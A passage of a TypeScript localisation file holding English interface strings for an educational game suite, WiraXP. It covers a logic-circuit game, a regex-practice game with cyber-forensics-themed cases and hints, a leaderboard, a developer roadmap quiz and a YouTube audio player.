			zoomInTitle: 'Zoom In (+)',
			exitFullscreenTitle: 'Exit Fullscreen Board',
			enterFullscreenTitle: 'Expand Board Canvas',
			exitFullBtn: 'Exit Full',
			fullBtn: 'Full',
			ariaLabel: 'Logic Circuit Breadboard',
			disconnectWireTitle: 'Click to disconnect this wire',
			deleteComponentTitle: 'Delete Component',
			vaultCracked: 'VAULT CRACKED',
			vaultLocked: 'LOCKED (0)',
			inputPinAria: (idx: number, label: string) => `Input Pin ${idx} on ${label}`,
			inputPinTitle: (idx: number, val: number) => `Input Pin ${idx} (Value: ${val})`,
			outputPinAria: (label: string) => `Output Pin on ${label}`,
			outputPinTitle: 'Output Pin (Click target input pin)',
			oscilloscopeTitle: '● CIRCUIT OSCILLOSCOPE',
			activeNets: (n: number) => `${n} nets`,
			wiresFooter: (n: number) => `Wires: ${n}`,
			panZoomFooter: 'Ctrl+Scroll to Zoom • Drag empty area to pan'
		},
		exitModal: {
			title: 'Exit LogicLab.exe',
			bodyPrefix: 'Are you sure you want to exit ',
			bodySuffix: '? Any unsaved wire connections will be lost.',
			confirmBtn: 'Yes, Exit'
		},
		vaultSolved: {
			title: 'Experiment Completed - Vault Cracked!',
			ribbon: 'MISSION COMPLETED • VAULT UNLOCKED',
			rankPrefix: 'RANK',
			circuitVerified: 'CIRCUIT VERIFIED',
			basePoints: 'Base Points:',
			wireBonus: 'Wire Efficiency Bonus:',
			timeBonus: 'Time Bonus:',
			totalScore: 'TOTAL SCORE:',
			backToLab: 'Back to Lab',
			nextExperiment: 'NEXT EXPERIMENT →',
			finishAndArchive: 'COMPLETE & BACK TO ARCHIVE',
			timeWires: (sec: number, wires: number, par: number) => `Time: ${sec}s • Wires: ${wires}/${par}`,
			chiefArchitect: 'CHIEF ARCHITECT',
			seniorEngineer: 'SENIOR ENGINEER',
			labTechnician: 'LAB TECHNICIAN'
		}
	},
	regexDetective: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset all case investigations and score?',
		confirmBtn: 'Confirm',
		cancelBtn: 'Cancel',
		archiveTitle: 'Cyber Forensics Case Archive',
		casesSubtitle: 'Select a forensics dossier to launch the regex scanner and recover evidence.',
		searchPlaceholder: 'Search case title or code...',
		filterAll: 'All',
		filterSolved: 'Solved',
		filterUnlocked: 'Available',
		agentProfile: 'Special Agent Dossier',
		totalScore: 'Total Score',
		casesSolved: 'Cases Solved',
		handbookBtn: 'Regex Field Guide',
		closeHandbook: 'Close Handbook',
		runCase: 'Open Case Dossier',
		backToArchive: 'Back to Cases',
		regexInputPlaceholder: 'Enter regex pattern (e.g. EGG-\\d{4})...',
		caseSolvedTitle: 'Evidence Recovered & Case Solved!',
		nextCase: 'Next Case',
		retryCase: 'Retry Case',
		briefingLabel: 'Mission Briefing',
		evidenceFileLabel: 'Evidence File',
		clueHintLabel: 'Clue & Hint',
		radarLabel: 'Target Radar',
		evidenceLocker: 'Evidence Locker',
		fieldManual: 'Field Manual',
		detective: 'Detective:',
		radar: 'Radar:',
		target: 'Target',
		captured: 'Captured',
		trap: 'Trap',
		syntaxError: 'Syntax Error',
		falseLeadCaptured: 'False Lead Captured!',
		readyToVerify: 'Ready to Verify!',
		scanning: 'Scanning...',
		missionStatus: 'Mission Status & Objectives',
		clue: 'Clue:',
		cluesMatched: 'Clues Matched',
		timer: 'Timer',
		estScore: 'Est. Score',
		patternCracker: 'Regex Pattern Cracker:',
		testMatchBtn: 'TEST MATCH',
		hintBtn: 'HINT (-150)',
		hintsTitle: 'Detective Hints',
		toolPalette: 'Tool Palette:',
		failure: {
			emptyQuery: {
				title: 'EMPTY QUERY',
				subtitle: 'RegEx pattern is empty!',
				banner: 'Enter a RegEx pattern first or click the helper chips below.'
			},
			syntaxError: {
				title: 'SYNTAX ERROR',
				subtitle: 'Broken RegEx structure!',
				banner: 'Invalid RegEx syntax. Check parentheses or escaping.'
			},
			falseLead: {
				title: 'FALSE LEAD!',
				subtitle: 'Contaminated by red traps!',
				banner: 'Pattern is too broad! Look at the RED highlighted text in the evidence document.'
			},
			incomplete: (matched: number, expected: number) => ({
				title: 'INCOMPLETE',
				subtitle: `Only ${matched} of ${expected} clues`,
				banner: `Target incomplete (${matched}/${expected} clues found). Expand or adjust your pattern.`
			}),
			allHintsUsed: 'All field hints for this case have already been unlocked.'
		},
		matchesFound: (n: number, expected: number) => `${n} / ${expected} matches verified`,
		cases: {
			1: {
				title: 'The Golden Egg Heist',
				briefing: 'A smuggling syndicate planted fake serial numbers. Isolate genuine golden egg serials starting with "EGG-" followed by exactly 4 digits.',
				clueHintText: 'Starts with "EGG-" followed by 4 digits.',
				hints: ['Use \\d for digits.', 'Use {4} for an exact length of 4.']
			},
			2: {
				title: 'Filtering Suspect Emails',
				briefing: 'Filter all internal communications ending with @horizon.ac.id from network interception logs.',
				clueHintText: 'Capture the username to the left of @, then the @horizon.ac.id domain.',
				hints: ['Use [\\w.]+ for the username.', 'Use \\. for a literal dot.']
			},
			3: {
				title: 'Locating Attacker IP',
				briefing: 'Extract all valid IPv4 addresses (four 1–3 digit octets separated by dots).',
				clueHintText: 'IPv4 format consists of 4 number blocks and 3 dots.',
				hints: ['Use {1,3} for 1–3 digit length.', 'Separate blocks with \\.']
			},
			4: {
				title: 'Malicious Payload Tokens',
				briefing: 'Secure valid tokens starting with "#TOKEN_", followed by 8 uppercase alphanumeric characters, ending with "!".',
				clueHintText: 'Lock the #TOKEN_ prefix, then 8 uppercase letters/digits, then !.',
				hints: ['Use character class [A-Z0-9].', 'Add quantifier {8}.']
			},
			5: {
				title: 'Crack The Master Egg Vault',
				briefing: 'Capture vault key codes formatted as "VAULT-", 3 uppercase division letters, a hyphen, and a 4-digit PIN.',
				clueHintText: 'Prefix VAULT-, then 3 uppercase letters, hyphen, and 4 digits.',
				hints: ['Separate the 3 segments with hyphens.', 'Watch out for lowercase letters.']
			},
			6: {
				title: 'Time Log Anomaly',
				briefing: 'Find timestamps with specific HH:MM:SS format recorded in the late-night activity logs.',
				clueHintText: 'Three pairs of 2-digit numbers separated by colons.',
				hints: ['2-digit number = \\d{2}', 'Separator = :']
			},
			7: {
				title: 'The Burner Phone',
				briefing: 'Trace international phone numbers starting with +62 followed by 9 to 13 digits.',
				clueHintText: 'Escape the plus sign, then follow with 9–13 digits.',
				hints: ['Escape the plus sign with \\+', 'Range {9,13}']
			},
			8: {
				title: 'Underground Hashtags',
				briefing: 'Capture all covert hashtags starting with # followed by letters, digits, or underscores only.',
				clueHintText: 'Hash character followed by one or more word characters.',
				hints: ['Word character = \\w', 'One or more = +']
			},
			9: {
				title: 'Fugitive License Plate',
				briefing: 'Find Jakarta vehicle plates (prefix B) containing a space, 1-4 digits, a space, and 1-3 trailing letters.',
				clueHintText: 'Letter B, space, flexible digits, space, trailing letters.',
				hints: ['Space = \\s', 'Fixed prefix = B']
			},
			10: {
				title: 'Hidden Hex Colors',
				briefing: 'A hacker embedded messages inside CSS files. Capture hexadecimal color codes (# followed by exactly 3 or 6 hex characters).',
				clueHintText: 'Hash symbol followed by 3 or 6 characters from a-f, A-F, 0-9.',
				hints: ['Hex range = [0-9a-fA-F]']
			},
			11: {
				title: 'Phishing Links',
				briefing: 'Filter suspicious URLs (http or https, alphanumeric domain, minimum 2-letter TLD).',
				clueHintText: 'http with optional s, then ://, domain, and TLD.',
				hints: ['Optional s = s?', 'TLD = \\.[a-z]{2,}']
			},
			12: {
				title: 'Leaked ID Cards',
				briefing: 'Prevent identity theft leaks. Find standalone 16-digit national identity numbers.',
				clueHintText: '16 digits bounded by word boundaries (not part of a longer number).',
				hints: ['Word boundary = \\b']
			},
			13: {
				title: 'Black Market Prices',
				briefing: 'Identify Indonesian Rupiah prices starting with Rp followed by numbers with proper period thousand separators.',
				clueHintText: 'Rp then 1-3 digits, followed by repeating (dot + 3 digits) groups.',
				hints: ['Non-capturing group = (?:...)']
			},
			14: {
				title: 'Tampered Dates',
				briefing: 'Find valid calendar dates formatted as YYYY-MM-DD with plausible months (01-12) and days (01-31).',
				clueHintText: '4-digit year, hyphen, valid month 01-12, hyphen, valid day 01-31.',
				hints: ['Use the OR operator | inside a group (?:...)']
			},
			15: {
				title: 'Classified Documents',
				briefing: 'Search filenames consisting of letters, digits, or dashes ending with pdf, docx, or xlsx extensions.',
				clueHintText: 'Filename characters, literal dot, then an OR group for the 3 extensions.',
				hints: ['OR operator = |']
			},
			16: {
				title: 'Rogue GPS Coordinates',
				briefing: 'Secure latitude and longitude coordinates containing optional minus signs and decimals, separated by a comma and space.',
				clueHintText: 'Optional minus, digits, dot, decimals, comma, optional space, longitude.',
				hints: ['Optional minus sign = -?']
			},
			17: {
				title: 'Spoofed MAC Address',
				briefing: 'Trace device MAC addresses: 6 pairs of hexadecimal characters separated by colons or hyphens.',
				clueHintText: 'Repeat (2 hex chars + separator) 5 times, ending with the final 2 hex chars.',
				hints: ['Repeat group 5 times: (?:...){5}']
			},
			18: {
				title: 'The Strong Password',
				briefing: 'Find encrypted passwords at least 8 characters long, containing uppercase letters, digits, and symbols (!@#$%^&*).',
				clueHintText: 'Use lookaheads (?=.*[...]) to enforce requirements, then validate total length.',
				hints: ['Lookaheads do not consume characters; they only peek ahead.']
			},
			19: {
				title: 'Web Scraper (HTML)',
				briefing: 'Scrape complete HTML link tags matching <a href="..."> along with their enclosed anchor text.',
				clueHintText: 'Opening <a tag with href attribute, match URL with negated [^"], then closing tag.',
				hints: ['Lazy quantifier .*? prevents greedy over-matching.']
			},
			20: {
				title: "The EGG's Final Core",
				briefing: 'Final Exam! Extract the Base64 Master Token consisting of 12 to 24 alphanumeric characters ending strictly with "==".',
				clueHintText: '10 to 22 alphanumeric characters, strictly ending with ==.',
				hints: ['Time to combine everything you have learned.']
			}
		},
		difficulty: {
			Tutorial: 'Tutorial',
			Easy: 'Easy',
			Medium: 'Medium',
			Hard: 'Hard',
			BOSS: 'BOSS',
			'S-BOSS': 'S-BOSS'
		},
		evidenceLogTab: (matched: number, expected: number) => `Evidence Log (${matched}/${expected})`,
		missionCrackerTab: 'Mission & Cracker',
		confidentialPrefix: 'CONFIDENTIAL',
		radarOn: 'ON',
		radarOff: 'OFF',
		statusLabel: 'Status:',
		helperTokens: {
			'\\d': { label: '\\d (Digit)', desc: 'Digits 0-9' },
			'\\w': { label: '\\w (Word)', desc: 'Letters, digits, _' },
			'{4}': { label: '{4} (Exact 4)', desc: 'Exactly 4 characters' },
			'+': { label: '+ (1 or more)', desc: '1 or more times' },
			'[A-Z]': { label: '[A-Z] (Upper)', desc: 'Uppercase letters' }
		},
		tooltips: {
			partialMatch: 'Partial target match — complete the pattern!',
			falseLead: 'False Lead / Trap!',
			targetClue: 'Target clue to capture'
		},
		detectiveOnDuty: 'Detective on Duty:',
		casesCleared: 'Cases Cleared:',
		searchEvidenceLabel: 'Search Evidence:',
		searchEvidencePlaceholder: 'Search cases, files, levels...',
		filterStatusLabel: 'Filter Status:',
		filterLocked: 'Locked',
		manualBtn: 'Manual',
		detectiveHandbook: 'Detective Handbook',
		filesCount: (n: number) => `${n} Files`,
		noEvidenceFound: (q: string) => `0 Evidence files matching "${q}"`,
		badgeSolved: (score: number) => `SOLVED (${score} pts)`,
		badgeReady: 'READY TO CRACK',
		badgeLocked: (prevId: number) => `LOCKED (#${prevId})`,
		reInvestigate: 'Re-Investigate',
		openInvestigate: 'Open & Investigate',
		caseSolved: {
			title: 'Case Solved — Evidence Verified!',
			rankPrefix: 'RANK',
			streakBadge: (n: number) => `${n}x STREAK!`,
			allEvidenceClean: 'All valid evidence isolated with 0 traps!',
			caseCracked: 'CASE CRACKED',
			basePoints: 'Base Points:',
			timePenalty: (sec: number, pts: number) => `Time Penalty (${sec}s × 2): -${pts} pts`,
			hintPenalty: (hints: number, pts: number) => `Hint Penalty (${hints} × 150): -${pts} pts`,
			totalScore: 'TOTAL CASE SCORE:',
			callSignLabel: 'Detective Call-Sign (Auto-saved to WiraXP):',
			backToArchives: 'Back to Archives',
			nextCase: (id: number) => `Next Case (#${id})`,
			allCasesCompleted: 'ALL CASES COMPLETED!',
			masterSleuth: 'MASTER SLEUTH',
			seniorDetective: 'SENIOR DETECTIVE',
			fieldAgent: 'FIELD AGENT'
		},
		handbook: {
			title: 'Detective Field Manual v1.0',
			tabHowTo: '1. How to Play',
			tabCheatsheet: '2. Regex Cheat Sheet',
			tabScoring: '3. Arcade Scoring',
			quickGuideTitle: 'Quick guide',
			quickGuideSubtitle: 'Four steps to crack a case',
			steps: {
				s1: 'Read the case target in the right-hand mission briefing.',
				s2: 'Formulate your Regex pattern in the input box (type or click token buttons).',
				s3Before: 'Watch valid evidence text light up in ',
				s3Mark: 'neon yellow',
				s3After: ' in real-time.',
				s4Before: 'Click ',
				s4Button: 'TEST MATCH',
				s4After: ' once all target clues are isolated with zero false leads.'
			},
			tipLabel: 'Tip:',
			tipBody: {
				part1: 'Use ',
				part2: ' for numbers and ',
				part3: ' for exact length!'
			},
			cheatTitle: 'Essential regex tokens',
			cheatSubtitle: 'Keep this handy',
			colToken: 'TOKEN',
			colMeaning: 'MEANING',
			tokens: {
				d: 'Digit (0-9)',
				w: 'Word character (letter, digit, _)',
				n: 'Exact count (exactly n times)',
				plus: 'One or more (1 or more times)',
				upper: 'Uppercase (A-Z)',
				dot: 'Literal dot (actual period)'
			},
			exampleLabel: 'Example:',
			exampleNote: '(4 digits, one authentic clue)',
			scoringTitle: 'Arcade Detective Scoring',
			scoringIntro: 'Each case calculates your score automatically:',
			scoringFormula: 'Score = Base Points (1,000 / 1,500) - (Seconds × 2) - (Hints × 150)',
			scoringOutro: {
				before: 'The faster you crack the pattern without opening hints, the higher the score saved to your ',
				profile: 'Detective Profile',
				mid: ' (minimum score per case is ',
				min: '100 pts',
				after: ').'
			},
			footerBrand: 'WiraXP • Field support',
			understoodBtn: 'Understood, Back to Case'
		}
	},
	scoreboard: {
		syncing: 'Syncing...',
		refresh: 'Refresh',
		totalBestScore: 'Total Best Score',
		arcadeRun: 'Arcade Run (Per Case)',
		allCases: (appName: string) => `All Cases (${appName})`,
		searchPlaceholder: 'Search player call-sign...',
		rank: 'Rank',
		callSign: 'Player Call-Sign',
		application: 'Application',
		stageCase: 'Stage / Case',
		metrics: 'Metric Details',
		time: 'Time',
		score: 'Score',
		loadingRecords: 'Loading leaderboard records...',
		emptyFilterMessage: 'No score records found for this filter. Complete a case or level to set the first record!',
		modeLabel: 'Mode:',
		modeTotalBest: 'Total Best Score per Player',
		modeArcadeRun: 'Arcade Run (Duplicate Names Allowed)',
		showingTopRecords: (count: number) => `Showing top ${count} records`,
		rankChampion: 'RANK #1 CHAMPION',
		rankRunnerUp: 'RANK #2 RUNNER-UP',
		rankContender: 'RANK #3 CONTENDER'
	},
	roadmapQuest: {
		playerBadge: 'Player Badge',
		careerTracks: 'Career Tracks',
		score: 'Score:',
		totalXp: 'Total XP:',
		stars: 'Stars:',
		explorerProfile: 'Explorer Profile',
		hideProfile: 'Hide Profile',
		showProfileFilter: 'Profile & Filter',
		noMatchingStations: (query: string) => `No stations match "${query}".`,
		nodesCleared: 'Nodes Cleared:',
		searchPlaceholder: 'Search HTTP, Git, Flexbox, SQL...',
		searchLabel: 'Search Station / Topic:',
		filterLabel: 'Filter Station Status:',
		allStations: (n: number) => `All Stations (${n})`,
		mastered: 'Mastered',
		locked: 'Locked',
		openHandbook: 'Open Dev Handbook',
		openSkillTree: 'Open Interactive Skill-Tree Map',
		masteredBadge: 'MASTERED',
		readyToPlayBadge: '▶ READY TO PLAY',
		lockedBadge: (prevOrder: number) => `LOCKED (Complete Station #${prevOrder})`,
		replayStation: '↻ Replay Station',
		enterPlayground: '▶ Enter Playground',
		baseXp: (xp: number) => `+${xp} Base XP`,
		backToArchive: '⬅ Archive',
		backToMissionList: 'Back to Mission List',
		viewMap: 'View Map',
		nextStation: (order: number) => `Next Station (#${String(order).padStart(2, '0')})`,
		stationsAndBosses: (stations: number, bosses: number) => `${stations} STATIONS • ${bosses} BOSSES`,
		lockedStationWarning: (order: number, title: string, prevOrder: number) =>
			`Station #${String(order).padStart(2, '0')} (${title}) is still locked! Complete Station #${String(prevOrder).padStart(2, '0')} first.`,
		finalBossReady: 'FINAL BOSS READY',
		solveOnRight: 'SOLVE ON RIGHT',
		lockedFinishPrev: (order: number) => `LOCKED — Finish #${String(order).padStart(2, '0')}`,
		currentMissionBadge: 'Current mission',
		stationsPerTrack: '10 Stations / Track',
		activeMicroPuzzle: 'Active Micro-Puzzle',
		missionOrder: (order: number, title: string) => `Mission #${String(order).padStart(2, '0')}: ${title}`,
		howToPlayTitle: 'How to Play (Step by Step)',
		timeLabel: 'TIME',
		progressLabel: (current: number, total: number) => `PROGRESS (${current}/${total})`,
		alignVerticalLabel: '2. align-items (Vertical):',
		hintLabel: 'Hint:',
		routeRejected: 'ROUTE REJECTED',
		clickGreenGateHint: 'Click the green gate above to route the packet!',
		hintUnlocked: '[ Hint Unlocked ]',
		useHintCost: '[ ? Hint (-50 XP) ]',
		exitConfirmTitle: 'Exit RoadmapQuest.exe',
		exitConfirmBody: 'Exit RoadmapQuest.exe? Your mastered stations and XP are already saved.',
		yesExit: 'Yes, Exit',
		cancelExit: 'Cancel',
		statusBar: (callSign: string, trackTitle: string, score: number, xp: number) =>
			`Explorer: ${callSign} | Track: ${trackTitle} | WiraXP OS`,
		stationSolved: {
			finalBossCleared: 'FINAL BOSS CLEARED!',
			midBossDefeated: 'MID-BOSS DEFEATED!',
			stationMastered: 'Station Mastered!',
			devXp: 'Developer XP:',
			bannerFinalBoss: 'FINAL EGG CRACKED!',
			bannerMidBoss: 'ACT I MID-BOSS CLEARED!',
			bannerCompleted: 'MISSION COMPLETED',
			stampFinalBoss: 'EGG CRACKED',
			stampMidBoss: 'MID-BOSS CLEARED',
			stampMastered: 'STATION MASTERED',
			descFinalBoss: 'Amazing! All 10 stations on this track have been conquered!',
			descMidBoss: 'Act I complete! The gate to Stations #06–#10 is now open.',
			descMastered: 'Simulation verified! The next station is now unlocked.',
			rankLabel: (rank: string) => `${rank} RANK`,
			arcadeScore: 'Arcade Score:'
		},
		menu: {
			file: 'File',
			backToArchive: 'Back to Roadmap Archive',
			restartActiveStation: 'Restart Active Station',
			resetAllProgress: 'Reset All Track Progress...',
			exitApp: 'Exit RoadmapQuest.exe',
			edit: 'Edit',
			clearPuzzleSlots: 'Clear Puzzle Slots',
			careerTracks: 'Career Tracks',
			simulation: 'Simulation',
			requestHint: 'Request Hint (-50 XP)',
			resetTimerBoard: 'Reset Timer & Board',
			help: 'Help',
			openHandbook: 'Open Dev Handbook'
		},
		handbook: {
			title: 'Developer Field Handbook — 30-Station Reference',
			close: 'Close Handbook',
			tabs: {
				http: 'HTTP & Security',
				git: 'Git & Frontend',
				flexbox: 'CSS Flexbox',
				backend: 'Backend & DevOps'
			},
			httpTitle: 'HTTP Status Codes Cheat Sheet (Act I & II)',
			httpDesc200: 'Success (200 OK) or new resource created (201 Created).',
			httpDesc301: 'Permanent redirect (e.g. HTTP port 80 to HTTPS 443).',
			httpDesc400: 'Invalid client input (400) or invalid signature (422).',
			httpDesc401: 'Not logged in/expired token (401) or access/CORS denied (403).',
			httpDesc404: 'Not found (404), duplicate conflict (409), rate-limited (429).',
			httpDesc500: 'Server crash (500), bad gateway (502), unavailable (503), timeout (504).',
			gitTitle: 'Frontend, Git & Build Workflow',
			gitSemanticHtml: 'Semantic HTML5:',
			gitFlow: 'Git Flow:',
			gitAsyncFetch: 'Async Fetch:',
			gitDeploy: 'Production Deploy:',
			flexboxTitle: 'CSS Flexbox Alignment',
			flexboxIntroPrefix: 'Adjust the combination of these two properties on a',
			flexboxIntroSuffix: 'container:',
			flexboxJustifyDesc: 'Horizontal axis (flex-start = left, center = middle, flex-end = right).',
			flexboxAlignDesc: 'Vertical axis (flex-start = top, center = middle, flex-end = bottom).',
			backendTitle: 'Backend & Cloud DevOps Workflow',
			backendSql: 'SQL & ACID:',
			backendRedis: 'Redis Cache-Aside:',
			backendDocker: 'Docker & Terraform:',
			backendCloud: 'Cloud Release:'
		},
		skillTree: {
			actOneTitle: 'ACT I — Foundation Route (Stations #01 – #05)',
			midBossAt: 'Mid-Boss at #05',
			youAreHere: 'YOU ARE HERE',
			bridgeToAdvanced: 'Bridge to Advanced Mastery',
			actTwoTitle: 'ACT II — Production Mastery (Stations #06 – #10)',
			finalBossAt: 'Final Boss at #10'
		},
		archive: {
			hideProfile: '▲ Hide Profile',
			profileAndFilter: '▼ Profile & Filter',
			stationsAndChallenges: (trackTitle: string) => `Stations & Challenges (${trackTitle})`,
			selectStationPrompt: 'Select a station to enter the Playground',
			noMatchFilter: (query: string) => `No stations match the filter "${query}".`,
			mobileMapTab: 'Skill-Tree Map',
			mobilePuzzleTab: 'Active Puzzle',
			mobileProfileTab: 'Tracks & Profile'
		},
		puzzle: {
			remove: 'Remove',
			clickCardToInsert: 'CLICK A CARD BELOW TO INSERT:',
			placed: 'PLACED',
			selectPlus: '+ SELECT',
			packetOf: (current: number, total: number) => `PACKET #${current} OF ${total}`,
			chooseRightGate: 'CHOOSE THE RIGHT RESPONSE GATE:',
			selectGate: 'SELECT',
			targetZone: 'TARGET ZONE',
			justifyHorizontal: '1. justify-content (Horizontal):',
			packetPassedGate: (idx: number, endpoint: string, code: string) =>
				`Packet #${idx} (${endpoint}) passed gate ${code}!`,
			wrongGateError: (code: string, prompt: string) =>
				`Gate ${code} is wrong for "${prompt}". Try another status gate!`
		}
	},
	wiraTunes: {
		subtitle: 'Retro Audio & Background Deck',
		deckTab: (count: number) => `DECK (${count})`,
		guidebook: 'Guidebook',
		backToPlayer: 'Back to Music Player',
		watchOnYouTube: 'Watch on YouTube',
		prevTrack: 'Previous Track',
		nextTrack: 'Next Track',
		rewind15s: 'Rewind 15s',
		forward15s: 'Forward 15s',
		play: 'Play',
		pause: 'Pause',
		cycleSpeedTitle: 'Change playback speed',
		seekAriaLabel: 'Seek track position',
		volShort: 'VOL',
		volumeAriaLabel: 'Volume',
		loadingTrack: 'Loading track...',
		playlistCount: (count: number) => `AUDIO PLAYLIST (${count})`,
		resetDefault: 'Reset Default',
		watchOriginalTitle: 'View original video on YouTube',
		removeTrackTitle: 'Remove from playlist',
		urlPlaceholder: 'Paste YouTube link (youtu.be / youtube.com)...',
		customTitlePlaceholder: 'Custom title (optional)...',
		addButton: '+ ADD',
		adding: 'LOADING...',
		embedDisclaimer: 'Audio is streamed via the official YouTube Embed (not owned by WiraXP).',
		clickToWatchVideo: 'Click to watch the video',
		invalidUrl: 'Invalid YouTube link. Please paste a valid YouTube video URL.',
		alreadyInPlaylist: 'Track is already in the playlist, playing now!',
		addedTrack: (title: string) => `Added: ${title}`,
		whatIsTitle: 'What is WiraTunes.exe?',
		audioOnlyDesc: 'WiraTunes.exe plays lo-fi beats, ambient audio, podcasts, and YouTube audio in Audio-Only mode without cluttering your screen, so you can stay focused on challenges in WiraXP.',
		deckControlsTitle: 'Controls & Deck Usage',
		guideControlAddLabel: 'Add Your Own Video / Track:',
		guideControlAddDesc: 'Paste a YouTube link (youtu.be or youtube.com/watch?v=...) in the bottom input and click + ADD. The video title is fetched automatically and saved in your browser.',
		guideControlNavLabel: 'Quick Navigation Controls:',
		guideControlNavDesc: 'Use -15s / +15s to rewind or fast-forward 15 seconds, and click Speed (1x → 2x) to speed up podcasts or study material.',
		guideControlPlaylistLabel: 'Manage Playlist:',
		guideControlPlaylistDesc: 'Click any title in the list to play it immediately, or press the X button on the right side of an item to remove it.',
		copyrightTitle: 'Copyright & Audio Attribution',
		copyrightDesc: 'All built-in music and user-added links are not owned by WiraXP and are streamed directly through the official YouTube Iframe Player API. All copyrights remain with the original creators on YouTube.',
		copyrightWatchHint: 'Use the "Watch on YouTube" button to visit the source video directly.'
	}
};
